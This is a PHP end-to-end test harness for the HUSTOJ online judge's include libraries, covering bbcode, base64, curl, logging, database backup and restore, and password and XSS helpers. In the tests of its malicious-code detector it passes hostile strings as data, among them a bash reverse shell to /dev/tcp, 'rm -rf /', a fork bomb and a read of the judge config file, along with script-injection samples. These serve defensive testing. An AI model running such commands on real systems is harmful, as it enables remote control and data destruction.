<?php
/**
 * Test-only unit harness for HUSTOJ include libraries.
 * Copied by Playwright specs into webroot/__e2e/unit.php at runtime and removed afterwards.
 * Never part of the application; excluded from coverage reports.
 */
ini_set('display_errors', '0');
error_reporting(E_ALL);

$WEB = dirname(__DIR__);
require_once $WEB . '/include/db_info.inc.php';

function jout($data)
{
    if (!headers_sent()) header('Content-Type: application/json; charset=utf-8');
    echo json_encode($data, JSON_UNESCAPED_UNICODE | JSON_PARTIAL_OUTPUT_ON_ERROR);
    exit(0);
}

function tmp_file($name, $content = '')
{
    $p = rtrim(sys_get_temp_dir(), '/\\') . DIRECTORY_SEPARATOR . 'e2e_' . $name . '_' . getmypid() . '_' . mt_rand(1000, 9999);
    file_put_contents($p, $content);
    return $p;
}

$case = isset($_GET['case']) ? $_GET['case'] : '';

if ($case === 'excel') {
    require_once $WEB . '/include/my_func.inc.php';
    $rows = array();
    for ($i = 0; $i < 1002; $i++) $rows[] = array('c1' => 'v' . $i, 'c2' => 'x' . $i);
    exportToExcel('e2e', array('col1', 'col2'), $rows, isset($_GET['cut']) ? (bool)$_GET['cut'] : true);
    exit(0);
}

if ($case === 'bbcode') {
    require_once $WEB . '/include/bbcode.php';
    $samples = array(
        'empty' => '',
        'plain' => 'plain text only',
        'tags' => '[b]b[/b][u]u[/u][sup]sup[/sup][sub]sub[/sub][/u] [/b]',
        'list' => '[ul][li]a[/li][/ul][ol][li]b[/li][/ol][li]outside[/li]',
        'table' => '[table][tr][td]a[/td][th]b[/th][/tr][/table][tr]x[/tr][td]y[/td]',
        'font' => '[font size=12]big[/font][font color=red]red[/font][font size=3 color=blue]both[/font][font]none[/font]',
        'code' => "[code]int main(){return 0;}[/code][code lang=python]print(1)[/code][code=abc]x[/code]",
        'code_unclosed' => '[code]never closed',
        'md' => '[md]# hi[/md][md]unclosed',
        'plist' => '[plist]1000,1001[/plist][plist=1000,1001,1002]title[/plist][plist]unclosed',
        'a' => '[a]http://x[/a][a=http://y]title[/a][a]unclosed',
        'img' => '[img]a.png[/img][img width=10 height=20]b.png[/img][img]unclosed',
        'unknown' => '[foo]bar[/foo]',
        'unmatched_close' => '[/b][/unknown]',
        'mixed' => 'text[b]bold [i]italic[/b] end',
        'encode' => '<div>x</div> [b]a & b[/b]',
    );
    $res = array();
    foreach ($samples as $k => $v) $res[$k] = bbcode_to_html($v);
    $unbalanced = '<div>a<span>b</div>';
    $res['filterDIV_unbalanced'] = filterDIV($unbalanced);
    $res['filterDIV_balanced'] = filterDIV('<div>a</div>');
    $GLOBALS['OJ_DIV_FILTER'] = true;
    $res['bbcode_filterdiv'] = bbcode_to_html($unbalanced);
    $GLOBALS['OJ_DIV_FILTER'] = false;
    jout($res);
}

if ($case === 'base64') {
    require_once $WEB . '/include/base64.php';
    $key = '3WiPZ+xr/yKf5OdQ6UATHYItebL8B0njk192cJRNagGm7hoECvFVpqw4DsMlzuXS=';
    // encode helper using the same custom alphabet (for round-trip assertions)
    $enc = function ($str) use ($key) {
        $out = '';
        $len = strlen($str);
        for ($i = 0; $i < $len; $i += 3) {
            $b1 = $i < $len ? ord($str[$i]) : 0;
            $b2 = $i + 1 < $len ? ord($str[$i + 1]) : 0;
            $b3 = $i + 2 < $len ? ord($str[$i + 2]) : 0;
            $c1 = $b1 >> 2;
            $c2 = (($b1 & 3) << 4) | ($b2 >> 4);
            $c3 = (($b2 & 15) << 2) | ($b3 >> 6);
            $c4 = $b3 & 63;
            $out .= $key[$c1] . $key[$c2];
            $out .= ($i + 1 < $len) ? $key[$c3] : '=';
            $out .= ($i + 2 < $len) ? $key[$c4] : '=';
        }
        return $out;
    };
    $res = array();
    foreach (array('hello', 'a', 'ab', 'abc', 'longer text 12345!') as $s) {
        $res[$s] = decode64($enc($s));
    }
    $res['badlen'] = decode64('abc');
    $res['empty'] = decode64('');
    jout($res);
}

if ($case === 'curl') {
    require_once $WEB . '/include/curl.php';
    $GLOBALS['remote_cookie'] = tmp_file('cookie', '');
    $res = array();
    $html = 'AAA<start>hello world<end>BBB';
    $res['part1'] = getPartByMark($html, '<start>', '<end>');
    $res['part2'] = getPartByMark($html, '<missing>', '<end>');
    $res['partmb1'] = getPartByMarkMB($html, '<start>', '<end>');
    $res['partmb2'] = getPartByMarkMB($html, '<missing>', '<end>');
    $res['dom1'] = get_domain('http://www.example.com/path/x');
    $res['dom2'] = get_domain('127.0.0.1:8080');
    $res['dom3'] = get_domain('http://localhost/foo');
    $res['dom4'] = get_domain('http://a.b.c.example.org:8080/');
    // closed local port fails fast; still exercises all curl option setup/exec paths.
    $dead = 'http://127.0.0.1:9/';
    $r = curl_get($dead . 'a?x=1');
    $res['get_false'] = ($r === false || $r === '');
    $r = curl_post($dead, array('a' => 'b'));
    $res['post_false'] = ($r === false || $r === '');
    $r = curl_post_urlencoded($dead, array('a' => 'b', 'c' => 'd'));
    $res['post_enc_false'] = ($r === false || $r === '');
    @unlink($GLOBALS['remote_cookie']);
    jout($res);
}

if ($case === 'logger') {
    require_once $WEB . '/include/logger.php';
    $GLOBALS['ip'] = '203.0.113.9';
    $file = tmp_file('log', '');
    $res = array();
    // enabled with all flags on, trace on
    $l1 = new Logger('tester', $file, 'Y-m-d H:i:s', true, true, true, true, true, true, true);
    $l1->info('hello %who%', array('who' => 'world'));
    $l1->warn('');
    $l1->logging('custom', 'direct');
    // enabled, pid only, url without host/params
    $l2 = new Logger('tester2', $file, 'Y-m-d', true, true, false, true, false, false, false);
    $l2->info('plain message');
    $l2->warn('warned');
    // disabled logger: nothing written
    $l3 = new Logger('off', $file, 'Y-m-d', false, false, false, false, false, false, false);
    $l3->info('should not appear');
    $res['log'] = file_get_contents($file);
    $res['has_world'] = strpos($res['log'], 'hello world') !== false;
    $res['has_trace'] = strpos($res['log'], 'tester') !== false;
    $res['has_off'] = strpos($res['log'], 'should not appear') !== false;
    @unlink($file);
    jout($res);
}

if ($case === 'backup') {
    require_once $WEB . '/include/backup.php';
    $res = array();
    // bad credentials -> constructor failure path
    $bad = new DatabaseTool(array(
        'host' => '127.0.0.1', 'port' => 1, 'user' => 'nobody', 'password' => 'x', 'database' => 'nope',
    ));
    $res['bad_error'] = $bad->getError();
    // empty database -> no tables branch
    $rootPdo = null;
    try {
        $rootPdo = new PDO('mysql:host=127.0.0.1;port=3306;charset=utf8mb4', 'root', 'root', array(PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION));
        $rootPdo->exec('CREATE DATABASE IF NOT EXISTS e2e_empty_db CHARACTER SET utf8mb4');
        $empty = new DatabaseTool(array(
            'host' => '127.0.0.1', 'port' => 3306, 'user' => 'root', 'password' => 'root',
            'database' => 'e2e_empty_db', 'target' => tmp_file('bak_empty', ''),
        ));
        $res['empty_handler_err'] = $empty->getError();
        $res['empty_backup'] = $empty->backup();
        $res['empty_error'] = $empty->getError();
    } catch (Throwable $e) {
        $res['empty_exc'] = $e->getMessage();
    }
    // backup real tables to temp target
    $target = tmp_file('bak_sql', '');
    $ok = false;
    $out = '';
    try {
        $db = new DatabaseTool(array(
            'host' => '127.0.0.1', 'port' => 3306, 'user' => 'root', 'password' => 'root',
            'database' => 'jol', 'charset' => 'utf8mb4', 'target' => $target,
        ));
        ob_start();
        $ok = $db->backup(array('news'));
        $out = ob_get_clean();
        $res['backup_ok'] = $ok;
        $res['backup_out'] = $out;
        $res['backup_file_size'] = filesize($target);
        $sql = file_get_contents($target);
        $res['backup_has_news'] = strpos($sql, 'INSERT INTO `news`') !== false;
        $res['backup_has_ddl'] = strpos($sql, 'CREATE TABLE `news`') !== false;

        // restore: missing file
        $res['restore_missing'] = $db->restore($target . '_nope');
        $res['restore_missing_err'] = $db->getError();
        // restore: invalid sql -> PDO exception caught
        $badSql = tmp_file('bad_sql', "INSERT INTO `no_such_table_e2e` VALUES (1);\n");
        ob_start();
        $res['restore_bad'] = $db->restore($badSql);
        ob_end_clean();
        $res['restore_bad_err'] = $db->getError();
        @unlink($badSql);
        // restore: harmless sql with all comment styles
        $goodSql = tmp_file('good_sql', "/* block\ncomment */\n-- line comment\n# hash comment\nSET @e2e_x = 1;\nSET @e2e_y = 2;\n");
        ob_start();
        $res['restore_good'] = $db->restore($goodSql);
        $goodOut = ob_get_clean();
        $res['restore_good_out'] = $goodOut;
        @unlink($goodSql);
        // backup: unwritable target -> fopen fail
        $fakeDir = rtrim(sys_get_temp_dir(), '/\\') . DIRECTORY_SEPARATOR . 'e2e_no_such_dir_' . mt_rand(1000, 9999) . DIRECTORY_SEPARATOR . 'x.sql';
        $db2 = new DatabaseTool(array(
            'host' => '127.0.0.1', 'port' => 3306, 'user' => 'root', 'password' => 'root',
            'database' => 'jol', 'target' => $fakeDir,
        ));
        $res['backup_unwritable'] = $db2->backup(array('news'));
        $res['backup_unwritable_err'] = $db2->getError();
    } catch (Throwable $e) {
        $res['exc'] = $e->getMessage();
    }
    @unlink($target);
    try { if ($rootPdo) $rootPdo->exec('DROP DATABASE IF EXISTS e2e_empty_db'); } catch (Throwable $e) {}
    jout($res);
}

if ($case === 'iploc') {
    require_once $WEB . '/include/iplocation.php';
    // Build a tiny synthetic QQWry database covering every redirect branch.
    function off3($n)
    {
        return substr(pack('V', $n), 0, 3);
    }
    $buf = pack('V', 8) . pack('V', 36) . str_repeat("\0", 28);
    $patch = function ($pos, $val) use (&$buf) {
        $buf = substr_replace($buf, off3($val), $pos, 3);
    };
    // record 0: flag 1 -> nested country offset flag 2 -> string, area flag 0 (empty)
    $e0 = strlen($buf);
    $buf .= pack('V', ip2long('1.0.0.255')) . chr(1);
    $pC0 = strlen($buf);
    $buf .= "\0\0\0";
    $c0 = strlen($buf);
    $buf .= chr(2);
    $pS0 = strlen($buf);
    $buf .= "\0\0\0";
    $buf .= chr(0); // area flag 0 -> empty area
    $s0 = strlen($buf);
    $buf .= "CN0\0";
    $patch($pC0, $c0);
    $patch($pS0, $s0);
    // record 1: flag 2 (country redirect) + area redirect flag 1
    $e1 = strlen($buf);
    $buf .= pack('V', ip2long('2.0.0.255')) . chr(2);
    $pS1 = strlen($buf);
    $buf .= "\0\0\0";
    $a1 = strlen($buf);
    $buf .= chr(1);
    $pS2 = strlen($buf);
    $buf .= "\0\0\0";
    $s2 = strlen($buf);
    $buf .= "AREA1\0";
    $s1 = strlen($buf);
    $buf .= "CN1\0";
    $patch($pS1, $s1);
    $patch($pS2, $s2);
    // record 2: default path (inline country, default area string)
    $e2 = strlen($buf);
    $buf .= pack('V', ip2long('3.0.0.255')) . "CN2\0" . "AREA2\0";
    // record 3: CZ88 special values
    $e3 = strlen($buf);
    $buf .= pack('V', ip2long('4.0.0.255')) . " CZ88.NET\0" . " CZ88.NET\0";
    $recs = array(
        array('1.0.0.0', $e0), array('2.0.0.0', $e1),
        array('3.0.0.0', $e2), array('4.0.0.0', $e3),
    );
    for ($i = 0; $i < 4; $i++) {
        $pos = 8 + $i * 7;
        $buf = substr_replace($buf, pack('V', ip2long($recs[$i][0])) . off3($recs[$i][1]), $pos, 7);
    }
    $dat = tmp_file('qqwry.dat', $buf);
    $res = array();
    $loc = new IpLocation($dat);
    $res['ip1'] = $loc->getlocation('1.0.0.5');
    $res['ip2'] = $loc->getlocation('2.0.0.5');
    $res['ip3'] = $loc->getlocation('3.0.0.5');
    $res['ip4'] = $loc->getlocation('4.0.0.5');
    @unlink($dat);
    $missing = new IpLocation($dat);
    $res['missing'] = $missing->getlocation('1.2.3.4');
    jout($res);
}

if ($case === 'myfunc') {
    require_once $WEB . '/include/my_func.inc.php';
    $GLOBALS['ip'] = '127.0.0.1';
    $res = array();

    $res['escape'] = escape_cpp_headers('<vector> <stdio.h> <not_a_header>');
    $res['normalize'] = normalizeSpaces("a\xC2\xA0b\xE2\x80\x8Bc");
    // getSafeZipPath branches
    $base = sys_get_temp_dir();
    $res['zip_ok'] = getSafeZipPath($base, 'a/b.txt');
    $zipErrors = array();
    foreach (array(null, '', "a\0b", '/abs', 'C:/win', '../up', 'a b/c', '././', 'a/../b') as $bad) {
        try {
            $r = getSafeZipPath($base, $bad);
            $zipErrors[] = 'NOERR:' . $r;
        } catch (Throwable $e) {
            $zipErrors[] = $e->getMessage();
        }
    }
    try {
        getSafeZipPath($base . '/definitely_missing_dir', 'a.txt');
        $zipErrors[] = 'NOERR';
    } catch (Throwable $e) {
        $zipErrors[] = $e->getMessage();
    }
    $res['zip_errors'] = $zipErrors;

    $res['loc'] = array(
        myLocation('10.1.48.1'), myLocation('10.1.48.200'), myLocation('10.1.44.5'),
        myLocation('10.44.1.1'), myLocation('10.1.56.7'), myLocation('10.1.55.9'),
        myLocation('10.99.1.1'), myLocation('8.8.8.8'),
    );
    $res['times'] = array();
    foreach (array(0, 5, 59, 60, 61, 65, 90, 3600, 3605, 3661, 7200, 86400, 90061, 90000, 604800, 3661000) as $v) {
        $res['times'][(string)$v] = formatTimeLength($v);
    }
    $res['simple'] = array(too_simple('abc'), too_simple('abcdefgh'), too_simple('abcdefgh1A!'));
    $res['subnet'] = array(
        is_ip_in_subnet('192.168.1.5', '192.168.0.0/16'),
        is_ip_in_subnet('10.0.0.1', '192.168.0.0/16'),
        is_ip_in_subnet('10.0.0.1', '10.0.0.0/8'),
    );
    // contest_locked / problem_locked true+false
    $res['locked_false'] = array(contest_locked(1007, 16), problem_locked(7000, 16));
    try {
        pdo_query("INSERT INTO contest (contest_id,title,start_time,end_time,defunct,private,contest_type,user_id) VALUES (1093,'locktest',DATE_SUB(NOW(),INTERVAL 1 HOUR),DATE_ADD(NOW(),INTERVAL 1 HOUR),'N',0,1,'admin')");
        pdo_query("INSERT INTO contest_problem (problem_id,contest_id,num) VALUES (1000,1093,0)");
        $res['locked_true'] = array(contest_locked(1093, 1), problem_locked(1000, 1));
    } catch (Throwable $e) {
        $res['locked_exc'] = $e->getMessage();
    }
    pdo_query("DELETE FROM contest_problem WHERE contest_id=1093");
    pdo_query("DELETE FROM contest WHERE contest_id=1093");

    // source_available variations
    $res['sa_nonexist'] = source_available(99999);
    $_SESSION[$OJ_NAME . '_user_id'] = 'testuser';
    $res['sa_own'] = source_available(1);
    $res['sa_other'] = source_available(2);
    $res['sa_contest'] = source_available(5, 1000);
    $_SESSION[$OJ_NAME . '_administrator'] = true;
    $res['sa_admin'] = source_available(2);
    unset($_SESSION[$OJ_NAME . '_administrator']);
    $_SESSION[$OJ_NAME . '_source_browser'] = true;
    $res['sa_sb'] = source_available(2);
    unset($_SESSION[$OJ_NAME . '_source_browser']);

    $res['subnet_contest'] = array(
        in_subnet_of_contest('192.168.1.5', 1009),
        in_subnet_of_contest('10.0.0.1', 1009),
        in_subnet_of_contest('10.0.0.1', 1000),
        in_subnet_of_contest('10.0.0.1', 99999),
    );
    $res['mapped'] = array(getMappedSpecial('xx0701yy'), getMappedSpecial('ab5702'), getMappedSpecial('zzzz'));
    $res['aaiw_len'] = strlen(aaiw('<p>hello world</p>'));
    $res['dates'] = array(is_date('2026-01-01'), is_date('2026/01/01'), add_days(5));

    // detect_malicious_code: exercise high/medium rules across language families
    $GLOBALS['OJ_GUARD_ALLOW'] = array('ALLOW_ME');
    $GLOBALS['OJ_MALICIOUS_GUARD'] = true;
    $res['mal_empty'] = detect_malicious_code('', 1);
    $res['mal_scratch'] = detect_malicious_code('System.out.println(1)', 23);
    $res['mal_shebang_pause'] = detect_malicious_code("#!/bin/bash\nsystem(\"pause\")\n", 1);
    $res['mal_allow'] = detect_malicious_code("system(ALLOW_ME)", 1);
    $res['mal_include_path'] = detect_malicious_code("#include </home/judge/etc/judge.conf>", 1);
    $res['mal_reboot'] = detect_malicious_code('reboot();', 1);
    $res['mal_asm'] = detect_malicious_code('__asm { int $0x80 }', 1);
    $res['mal_sys_c'] = detect_malicious_code('system("ls");', 1);
    $res['mal_java'] = detect_malicious_code('Runtime.getRuntime().exec("x");', 3);
    $res['mal_py'] = detect_malicious_code('import os; os.system("x")', 6);
    $res['mal_net'] = detect_malicious_code('bash -i >& /dev/tcp/1.2.3.4/1', 1);
    $res['mal_fork'] = detect_malicious_code('while(1) fork();', 1);
    $res['mal_fs'] = detect_malicious_code('rm -rf /', 1);
    $res['mal_unknown_lang'] = detect_malicious_code('asm("x"); system("ls");', -1);
    // medium-only: needs two distinct rules
    $res['mal_medium_two'] = detect_malicious_code("fork(); socket(1,2,3);", 1);
    $res['mal_medium_one'] = detect_malicious_code("fork();", 1);
    $GLOBALS['OJ_GUARD_MEDIUM_THRESHOLD'] = 1;
    $res['mal_medium_threshold1'] = detect_malicious_code("fork();", 1);
    unset($GLOBALS['OJ_GUARD_MEDIUM_THRESHOLD']);
    // many hits to trigger the 12 cap and long line trimming
    $many = "system(\"x\");\npopen(\"x\",\"r\");\nexecve(\"x\");\nchroot(\"x\");\nunshare(1);\nmount(\"a\");\n"
        . str_repeat('a', 400) . " system(\"y\");\nreboot();\nrm -rf /;\nbash -i >& /dev/tcp/1/1\n"
        . "while(1) fork();\nfork();\nfork();\nfork();\n";
    $res['mal_many'] = count(detect_malicious_code($many, 1));
    $res['mal_long_line'] = detect_malicious_code('x' . str_repeat('9', 300) . ' + system("a")', 1);
    $GLOBALS['OJ_GUARD_ALLOW'] = array();
    $GLOBALS['OJ_MALICIOUS_GUARD'] = false;
    $res['mal_disabled'] = detect_malicious_code('system("ls")', 1);
    unset($GLOBALS['OJ_MALICIOUS_GUARD']);
    unset($GLOBALS['OJ_GUARD_ALLOW']);

    $GLOBALS['bad_words'] = array('forbidden');
    $res['bad_words'] = array(has_bad_words('ok'), has_bad_words('this is FORBIDDEN'));

    // starred cached path + invalid username
    pdo_query("UPDATE users SET starred=1 WHERE user_id='vipuser'");
    $res['starred_cached'] = starred('vipuser');
    pdo_query("UPDATE users SET starred=0 WHERE user_id='vipuser'");
    $res['starred_invalid'] = starred('bad name');

    // password helpers
    $h = pwGen('secret');
    $res['pwcheck_ok'] = pwCheck('secret', $h);
    $res['pwcheck_bad'] = pwCheck('wrong', $h);
    $res['pwgen_md5'] = (pwGen(md5('x'), true) !== '');
    $old = md5('oldpass');
    $res['pwcheck_old_ok'] = pwCheck('oldpass', $old);
    $res['pwcheck_old_md5'] = pwCheck(md5('oldpass'), $old);
    $res['pwcheck_old_bad'] = pwCheck('bad', $old);
    $res['oldpw'] = array(isOldPW($old), isOldPW('short'), isOldPW(str_repeat('z', 32)));

    $res['valid_names'] = array(
        is_valid_user_name('abc_123-X'), is_valid_user_name('*star'), is_valid_user_name('bad name'),
        is_valid_user_name('a*'), is_valid_user_name(''),
    );
    $res['sec2str'] = sec2str(3661);
    $res['running'] = array(is_running(1000), is_running(1001));

    // check_ac paths
    $_SESSION[$OJ_NAME . '_user_id'] = 'testuser';
    $res['check_ac'] = array(
        check_ac(1000, 0, false), // AC exists -> Y
        check_ac(1000, 1, false), // WA only -> N
        check_ac(1000, 3, false), // none -> ''
        check_ac(1000, 0, true),  // noip: submitted -> ?
        check_ac(1000, 3, true),  // noip: none -> ''
    );

    $res['rxs'] = RemoveXSS('<script>alert(1)</script><img src=x onload="x">javascript:alert(1)&amp;');
    $res['rxs_entity'] = RemoveXSS('&#x6a;avascript:alert(1) &#0000106;avascript:');

    // mail check
    pdo_query("INSERT INTO mail (to_user,from_user,title,content,new_mail,in_date) VALUES ('testuser','admin','e2e-checkmail','x',1,NOW())");
    $res['checkmail_has'] = checkmail();
    pdo_query("UPDATE mail SET new_mail=0 WHERE to_user='testuser' AND title='e2e-checkmail'");
    $res['checkmail_none'] = checkmail();
    pdo_query("DELETE FROM mail WHERE title='e2e-checkmail'");

    // udp helpers
    $res['udp'] = send_udp_message('127.0.0.1', 1536, 'hello');
    $res['trigger'] = trigger_judge(1);
    $oldServer = $OJ_UDPSERVER;
    $OJ_UDPSERVER = '127.0.0.1:1536';
    $res['trigger_port'] = trigger_judge(2);
    $OJ_UDPSERVER = $oldServer;
    $oldHub = isset($OJ_JUDGE_HUB_PATH) ? $OJ_JUDGE_HUB_PATH : null;
    unset($GLOBALS['OJ_JUDGE_HUB_PATH']);
    $res['trigger_nohub'] = trigger_judge(3);
    if ($oldHub !== null) $GLOBALS['OJ_JUDGE_HUB_PATH'] = $oldHub;

    $res['rand'] = crypto_rand_secure(0, 10);
    $res['token_len'] = strlen(getToken(8));
    $res['token_len0'] = strlen(getToken(0));
    jout($res);
}

if ($case === 'myfunc_extra') {
    require_once $WEB . '/include/my_func.inc.php';
    $res = array();
    // source_available tricky branches: contest subnet/type mismatch and locked problem
    $_SESSION[$OJ_NAME . '_user_id'] = 'testuser';
    try {
        pdo_query("INSERT INTO contest (contest_id,title,start_time,end_time,defunct,private,contest_type,subnet,user_id) VALUES (1092,'subnettest',DATE_SUB(NOW(),INTERVAL 1 HOUR),DATE_ADD(NOW(),INTERVAL 1 HOUR),'N',0,0,'192.168.0.0/16','admin')");
        pdo_query("INSERT INTO contest (contest_id,title,start_time,end_time,defunct,private,contest_type,subnet,user_id) VALUES (1091,'subnettest2',DATE_SUB(NOW(),INTERVAL 1 HOUR),DATE_ADD(NOW(),INTERVAL 1 HOUR),'N',0,0,'127.0.0.0/8','admin')");
        pdo_query("INSERT INTO contest (contest_id,title,start_time,end_time,defunct,private,contest_type,user_id) VALUES (1093,'locktest',DATE_SUB(NOW(),INTERVAL 1 HOUR),DATE_ADD(NOW(),INTERVAL 1 HOUR),'N',0,1,'admin')");
        pdo_query("INSERT INTO contest_problem (problem_id,contest_id,num) VALUES (1000,1093,0)");
        $res['sa_type'] = source_available(1, 1092);
        $GLOBALS['ip'] = '192.168.1.5';
        $res['sa_type2'] = source_available(1, 1092);
        $GLOBALS['ip'] = '127.0.0.1';
        $res['sa_othercid'] = source_available(1, 1091);
        // owned solution whose problem is locked by active contest 1093 (problem 1000)
        $res['sa_locked'] = source_available(1, 0);
    } catch (Throwable $e) {
        $res['exc'] = $e->getMessage();
    }
    // solution with problem_id 0
    try {
        pdo_query("INSERT INTO solution (solution_id,problem_id,user_id,nick,in_date,result,language,ip,contest_id,valid,num,code_length) VALUES (9901,0,'testuser','t',NOW(),4,1,'127.0.0.1',0,1,-1,10)");
        $res['sa_pid0'] = source_available(9901, 0);
    } catch (Throwable $e) {
        $res['exc2'] = $e->getMessage();
        pdo_query("DELETE FROM solution WHERE solution_id=9901");
    }
    pdo_query("DELETE FROM solution WHERE solution_id=9901");
    pdo_query("DELETE FROM contest_problem WHERE contest_id IN (1091,1092,1093)");
    pdo_query("DELETE FROM contest WHERE contest_id IN (1091,1092,1093)");
    jout($res);
}

if ($case === 'pdo_extra') {
    require_once $WEB . '/include/pdo.php';
    $res = array();
    $GLOBALS['logger'] = new class {
        public $warns = array();
        function warn($m) { $this->warns[] = $m; }
    };
    $res['rdo_insert_ro'] = rdo_query("INSERT INTO mail (to_user,from_user,title,content) VALUES ('admin','admin','e2e_rdo_ro','x')");
    $res['rdo_update_ro'] = rdo_query("UPDATE mail SET new_mail=0 WHERE title='e2e_rdo_ro'");
    $res['rdo_select'] = count(rdo_query("SELECT 1")) > 0;
    $res['rdo_insert'] = rdo_query("INSERT INTO mail (to_user,from_user,title,content,in_date) VALUES ('admin','admin','e2e_rdo','x',NOW())");
    $res['rdo_update'] = rdo_query("UPDATE mail SET new_mail=0 WHERE title='e2e_rdo'");
    $res['rdo_inserted'] = count(pdo_query("SELECT * FROM mail WHERE title='e2e_rdo'")) > 0;
    $res['rdo_slow'] = rdo_query("SELECT SLEEP(3.1)");
    $res['pdo_slow'] = pdo_query("SELECT SLEEP(3.1)");
    $res['pdo_create'] = pdo_query("CREATE TABLE e2e_tmp_pdo (id int)");
    $res['pdo_drop'] = pdo_query("DROP TABLE e2e_tmp_pdo");
    $res['pdo_sel_fail'] = pdo_query("SELECT * FROM no_such_table_e2e");
    $res['pdo_upd_fail'] = pdo_query("UPDATE no_such_table_e2e SET x=1");
    $res['rdo_sel_fail'] = rdo_query("SELECT * FROM no_such_table_e2e");
    $res['rdo_upd_fail'] = rdo_query("UPDATE no_such_table_e2e SET x=1");
    $_SESSION[$OJ_NAME . '_administrator'] = true;
    ob_start();
    $res['pdo_upd_fail_admin'] = pdo_query("UPDATE no_such_table_e2e SET x=1");
    $res['pdo_sel_fail_admin'] = pdo_query("SELECT * FROM no_such_table_e2e");
    $res['rdo_upd_fail_admin'] = rdo_query("UPDATE no_such_table_e2e SET x=1");
    $res['rdo_sel_fail_admin'] = rdo_query("SELECT * FROM no_such_table_e2e");
    $res['echo_len'] = strlen(ob_get_clean());
    unset($_SESSION[$OJ_NAME . '_administrator']);
    pdo_query("DELETE FROM mail WHERE title IN ('e2e_rdo','e2e_rdo_ro')");
    $res['warns'] = count($GLOBALS['logger']->warns);
    jout($res);
}

if ($case === 'online_extra') {
    require_once $WEB . '/include/online.php';
    $res = array();
    $_SERVER['HTTP_X_FORWARDED_FOR'] = '203.0.113.5, 10.0.0.1';
    $_COOKIE['lip'] = ip2long('203.0.113.6');
    $GLOBALS['OJ_LIP_URL'] = 'http://lip.test';
    $GLOBALS['OJ_ONLINE'] = true;
    $o = new online();
    $res['rec'] = is_array($o->getRecord('203.0.113.6'));
    $res['rec_missing'] = $o->getRecord('203.0.113.250');
    $res['all'] = is_array($o->getAll());
    pdo_query("DELETE FROM online WHERE ip IN ('203.0.113.5','203.0.113.6','203.0.113.250')");
    jout($res);
}

if ($case === 'misc_extra') {
    require_once $WEB . '/include/my_func.inc.php';
    $res = array();
    $res['ftl'] = array(formatTimeLength(86405), formatTimeLength(36005), formatTimeLength(90061));
    jout($res);
}

jout(array('error' => 'unknown case', 'case' => $case));
